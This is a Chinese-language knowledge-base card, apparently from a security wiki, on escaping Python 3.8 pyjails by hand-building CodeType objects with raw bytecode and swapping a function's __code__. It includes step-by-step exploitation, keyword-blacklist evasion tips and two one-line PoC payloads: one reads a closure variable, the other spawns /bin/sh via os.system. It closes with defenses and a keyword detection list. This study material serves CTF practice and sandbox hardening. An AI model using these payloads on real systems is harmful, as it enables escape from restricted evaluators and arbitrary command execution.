---
id: binary-pwn-sandbox-escape-python-codetype-manual-construct-opcode
title: Python pyjail 手工构造 PyCodeObject：type(f.__code__)(...) 填任意字节码与 co_* 元数据并替换函数 __code__，执行手写 opcode 读闭包或调用 os.system
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: python-codetype-manual-construction-opcode
tags:
- sandbox-escape
- python
- pyjail
- codetype
- opcode
- bytecode
- cpython
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-22'
updated: '2026-11-22'
affected_versions: Python 3.8（原文探索环境）
verification:
  verified_by: verifier-V1009
  verified_at: '2026-11-22T22:49:15+08:00'
  notes: 已对照原文全文核对（原文无图）：CodeType 实例化、闭包 LOAD_DEREF 样例 hex 8800... 与回显 flag{2333}、os.system 样例 hex 64016400... 与 (None,0,/bin/sh) 常量表、版本差异说明均一致。核对中修正三处：3.8 必选参数应为14个（+可选 freevars/cellvars 共16个位置参数）；3.8 字节码为每条指令固定2字节 wordcode（原文 dis 步进2），非1字节opcode+可变操作数；命令样例前两条指令实为 LOAD_CONST 1(level=0)/LOAD_CONST 0(None) 再 IMPORT_NAME 0。affected_versions 保留原文明确写的 Python 3.8 探索环境。未验证点：未实机运行 PoC；os.system 样例原文只称会起 shell、无执行截图。dedup 与 web-python-codetype-function-code-hijack 等相关卡场景不同，独立保留。
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-python-codetype-manual-construct-opcode/
draft: false
kb_aliases:
- 手工构造 CodeType
- type(f.__code__) 构造代码对象
- Python Opcode 逃逸
- __code__ 替换执行任意字节码
- PyCodeObject 伪造
---

## 一句话结论

当 Python jail 只是黑名单过滤源码、但仍允许访问函数对象与 `type` 时，可以用 `type(f.__code__)(argcount, posonly, kwonly, nlocals, stacksize, flags, co_code, co_consts, co_names, co_varnames, filename, name, firstlineno, lnotab[, freevars, cellvars])` 手工构造一个 `PyCodeObject`，把任意 opcode 字节码和与之匹配的常量/名字/变名/自由变量元数据装进去，赋给目标函数 `__code__` 后调用该函数，即可按手写字节码在宿主上下文执行——读取闭包变量，或用 `IMPORT_NAME os` + `LOAD_METHOD system` 调起 `/bin/sh`。

## 原理

- **CodeType 可直接实例化**：`type((lambda: 0).__code__)` 就是 `types.CodeType`；其构造函数（CPython 3.8 为 14 个必选参数 + 可选 freevars/cellvars，共 16 个位置参数）接受任意字节串作为 `co_code`、任意元组作为 `co_consts`/`co_names`/`co_varnames` 等。只要各 opcode 的操作数索引与这些元组对得上，Python 虚拟机就会照单执行，不会校验它是否由源码编译器生成。
- **字节码格式**：`co_code` 是 wordcode 字节流，3.8（3.6 起）每条指令固定 2 字节（1 字节 opcode + 1 字节 oparg，多数指令忽略 oparg，索引大于 255 时用 EXTENDED_ARG）；`from opcode import opmap` 可把助记符转成字节。语义由 `ceval.c` 中对应 `TARGET(opcode)` 决定，如 `LOAD_CONST i` 压入 `co_consts[i]`、`LOAD_GLOBAL i` 压入 `co_names[i]`、`LOAD_DEREF i` 压入 `co_freevars[i]` 对应的闭包单元、`CALL_FUNCTION n` 弹参调用、`RETURN_VALUE` 退出栈帧。
- **替换 __code__ 即改写函数行为**：函数的 `__code__` 是普通可写属性（`func.__code__ = newcode`）；调用函数时 VM 用新代码对象建帧执行。闭包函数被替换后，帧的 `f_localsplus`/自由变量仍绑定原 `__closure__` 的 cell，因此 `LOAD_DEREF` 能读到外层作用域中本不可见的变量。
- **闭包读取样例**：把 `if flag != "": print(flag)` 编译成字节码 `8800 6401 6b03 7210 7400 8800 8301 0100 6400 5300`（LOAD_DEREF 0 / LOAD_CONST 1 / COMPARE_OP 3(!=) / POP_JUMP_IF_FALSE 16 / LOAD_GLOBAL 0 / LOAD_DEREF 0 / CALL_FUNCTION 1 / POP_TOP / LOAD_CONST 0 / RETURN_VALUE），配 `co_consts=(None,'')`、`co_names=('print',)`、`co_freevars=('flag',)` 赋给目标闭包函数，调用后打印出外层 `flag`（原文回显 `flag{2333}`）。
- **命令执行样例**：手工拼出 `LOAD_CONST 1 (level=0) / LOAD_CONST 0 (None) / IMPORT_NAME 0 ('os') / STORE_FAST 0 / LOAD_FAST 0 / LOAD_METHOD 1 ('system') / LOAD_CONST 2 ('/bin/sh') / CALL_METHOD 1 / POP_TOP / LOAD_CONST 0 / RETURN_VALUE` 的字节码（原文 hex `640164006c007d007c00a0016402a101010064005300`），配 `co_consts=(None,0,'/bin/sh')`、`co_names=('os','system')`、`co_varnames=('os',)`、`co_flags=67` 赋给函数并调用即可执行 shell；`os`/`system` 等关键字若在黑名单里，可用字符串拼接/编码在构造代码对象前生成 `co_consts`/`co_names` 规避。
- **为什么能逃逸**：jail 的黑名单通常只检查源码文本与少量内置名，而 `type`、函数对象的 `__code__`、`opcode` 语义仍是解释器原生能力；一旦能执行任意 opcode，就等价于任意代码执行（可任意读写内存/对象图，不受源码级过滤约束）。
- **版本差异**：不同 Python 版本 CodeType 构造参数数量/顺序不同（新版本增加 `co_exceptiontable`、限定参数等），需按目标版本的 `dir(code)` 与 CPython 源码对齐；`co_lnotab` 可用占位字节如 `\x00\x01\x08\x01`，只影响行号映射。

## 触发条件

- Python 环境（原文为 3.8）允许调用 `type` 并访问函数对象的 `__code__` 属性（典型 pyjail 的过滤盲区）。
- 存在可被替换 `__code__` 的函数对象（如题目提供的闭包函数、回调、装饰后的函数），或可先 `type(lambda:0)` 创建函数。
- 攻击者能按目标版本正确填写 CodeType 参数与操作数索引（否则报错或崩溃）。
- 该场景在“eval 直接可用但需要绕过变量可见性/关键字黑名单”或“compile/FunctionType 被禁但属性访问未禁”的 jail 中最有价值。

## 利用步骤

1. 在目标环境确认 `dir((lambda:0).__code__)` 与 CodeType 参数列表，记录 `co_argcount/posonly/kwonly/nlocals/stacksize/flags/...` 顺序。
2. 写一个与本机同版本的辅助函数，让 CPython 编译出想要的逻辑（如 `if flag != "": print(flag)` 或 `import os; os.system("/bin/sh")`），读取其 `co_code`、`co_consts`、`co_names`、`co_varnames`、`co_freevars` 作为模板。
3. 用 `type(target.__code__)(...)` 构造新代码对象，注意 `co_code` 中的操作数索引与常量/名字元组一一对应；`co_freevars`/`co_cellvars` 与目标函数闭包结构一致。
4. 赋值 `target.__code__ = newcode`，调用 `target()`；闭包样例应立即打印外层变量，命令执行样例应起 shell。
5. 若关键字被过滤，先把 `co_consts`/`co_names` 里的 `'os'`、`'system'`、`'/bin/sh'` 用拼接/编码生成，再构造代码对象。

## PoC

闭包变量读取（原文一行 payload，Python 3.8）：

```python
flag.__code__ = type(target.__code__)(0,0,0,0,2,19,bytes.fromhex('880064016b037210740088008301010064005300'),(None,''),('print',),(),'newcode.py','printflag',2,bytes.fromhex('00010801'),('flag',),())
# 调用 flag() 输出外层闭包中的 flag{2333}
```

手写 opcode 执行命令（构造后调用即可起 shell）：

```python
target.__code__ = type(target.__code__)(0,0,0,1,3,67,bytes.fromhex('640164006c007d007c00a0016402a101010064005300'),(None,0,'/bin/sh'),('os','system'),('os',),'newcode.py','target',8,bytes.fromhex('00010801'),('flag',),())
```

## 变体与关联

- 变体：只改 `co_consts`/`co_names` 再用原 `co_code` 的“常量替换”做法（原文第一个例子把常量 `'flag{0w0}'` 塞进另一函数的字节码）；适合只需要改输出/返回值时。
- 变体：用 `co_freevars`/`co_cellvars` 操纵闭包读写，或构造 `LOAD_GLOBAL`/`IMPORT_NAME`/`LOAD_METHOD` 组合实现任意函数调用。
- 变体：目标版本 CodeType 参数不同（如 3.11+ 增加 `co_exceptiontable` 与 `co_qualname`），需按版本调整；错误填写常导致段错误。
- 关联：[[binary-pwn-sandbox-escape-python-compile-functiontype-module-builtins]]（用 compile + FunctionType 自定义 globals 的路线；不手工构造 CodeType）。
- 关联：[[binary-pwn-sandbox-escape-python-codetype-none-dir-iterator-flag]]（题目侧用 CodeType 重建限制 consts/names 的对抗，本卡是攻击者主动构造）。
- 关联：[[binary-pwn-sandbox-escape-python-generator-code-consts-leak]]、[[binary-pwn-sandbox-escape-python-coroutine-cr-frame]]（从代码/帧对象泄露常量与内建的另一路线）。
- 审计要点：pyjail 过滤 `__class__`/`__subclasses__` 时也要考虑 `__code__`、`func_code`、`types`、`opcode` 等属性与模块；任何允许访问函数对象属性的表达式沙箱都存在该原语。

## 检测与防御

- 防御：不要用源码关键字黑名单做 Python 沙箱；使用 AST 白名单/受限解释器，并在操作系统级（子进程 + seccomp/容器 + 降权）隔离求值。
- 防御：禁止访问 `__code__`、`__closure__`、`type`、`types`、`opcode` 等属性/模块；对允许的表达式只提供纯函数与数据。
- 检测：表达式/源码中出现 `__code__`、`type(`、`CodeType`、`fromhex`、`co_consts`、`co_names`、`opcode` 等关键字；运行时出现异常 `SystemError`/段错误（CodeType 参数不匹配的常见表现）。
- 检测：Node/CPython 进程异常 import `os`、创建子进程或读取敏感文件；对解释器属性访问做审计钩子（`sys.addaudithook`）记录 `object.__setattr__`/`code.__new__` 等事件。
